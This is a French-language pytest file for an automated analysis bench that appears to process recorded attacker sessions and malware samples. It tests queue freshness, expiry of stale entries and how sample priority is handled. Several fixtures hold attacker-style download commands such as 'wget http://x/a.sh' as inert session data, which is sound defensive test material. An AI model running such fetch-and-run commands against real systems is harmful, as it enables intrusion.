# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""File du banc à jour (#4666) : l'arriéré de sessions est sauté, les échantillons ne sont jamais bloqués."""
import calendar
import time

from test_banc_auto_4574 import SHA_ELF, alimenter, env, session  # noqa: F401

from sas_analyse import banc_auto

# « Maintenant » = 13/12/2026 10:00 UTC ; seuil de fraîcheur 6 h = 04:00 UTC
T = calendar.timegm(time.strptime("20261213T100000Z", "%Y%m%dT%H%M%SZ"))
VIEILLE = "20261212T115257Z-" + "a" * 12
FRAICHE = "20261213T090000Z-" + "b" * 12


def _alim(banc, auditer, ech=None, **conf):
    c = {"banc_auto": True, "banc_auto_en_file": 20, "banc_auto_expiration_h": 48} | conf
    return banc_auto.alimenter(banc, ech or {}, c, auditer, banc_auto_lire, banc_auto_ecrire, T)


from sas_analyse import moteur  # noqa: E402
banc_auto_lire, banc_auto_ecrire = moteur.lire_json, moteur.ecrire_json


def test_arriere_saute_session_fraiche_en_file(env):
    banc, ecrire, audit, auditer = env
    ecrire(VIEILLE, session(VIEILLE, ["wget http://x/a.sh"]))
    ecrire(FRAICHE, session(FRAICHE, ["wget http://y/b.sh"]))
    b = _alim(banc, auditer)
    assert b["sessions"] == 1
    assert sorted(p.name for p in (banc / "file").iterdir()) == ["s-" + FRAICHE]
    assert any(ev == "sas_banc_arriere_saute" and ch["a"] == "20261213T040000Z" for ev, ch in audit)


def test_session_perimee_retiree_de_la_file(env):
    banc, ecrire, audit, auditer = env
    (banc / "file" / ("s-" + VIEILLE)).write_bytes(b"auto")
    (banc / "file" / ("s-" + "20261212T100000Z-" + "c" * 12)).write_bytes(b"manuel")   # manuelle : gardée
    _alim(banc, auditer)
    noms = sorted(p.name for p in (banc / "file").iterdir())
    assert "s-" + VIEILLE not in noms and len(noms) == 1
    assert ("sas_banc_file_perimee", {"cle": "s-" + VIEILLE}) in audit


def test_echantillon_passe_meme_file_de_sessions_pleine(env):
    banc, ecrire, audit, auditer = env
    for i in range(3):
        (banc / "file" / f"s-20261213T09000{i}Z-{'d' * 12}").write_bytes(b"auto")
    b = _alim(banc, auditer, {SHA_ELF: "2026-12-13"}, banc_auto_en_file=3)
    assert b["echantillons"] == 1 and (banc / "file" / SHA_ELF).exists()


def test_fraicheur_zero_garde_l_arriere(env):
    banc, ecrire, audit, auditer = env
    ecrire(VIEILLE, session(VIEILLE, ["wget http://x/a.sh"]))
    assert _alim(banc, auditer, banc_auto_fraicheur_h=0)["sessions"] == 1


def test_rattrapage_ancien_abandonne(env):
    banc, ecrire, audit, auditer = env
    banc_auto_ecrire(banc / "auto.json", {"curseur": VIEILLE, "echantillons": [], "signatures": {}, "fini": False,
                                          "sites": {}, "origines": {},
                                          "rattrapage": {"demande": "2026-12-08T12:04:58Z", "utilisateur": "root"}})
    ecrire(FRAICHE, session(FRAICHE, ["wget http://y/b.sh"]))
    _alim(banc, auditer)
    e = banc_auto_lire(banc / "auto.json", {}, 1 << 20)
    assert "rattrapage" not in e and e["curseur"] >= "20261213T040000Z"
    assert any(ev == "sas_banc_rattrapage_abandonne" for ev, _ in audit)
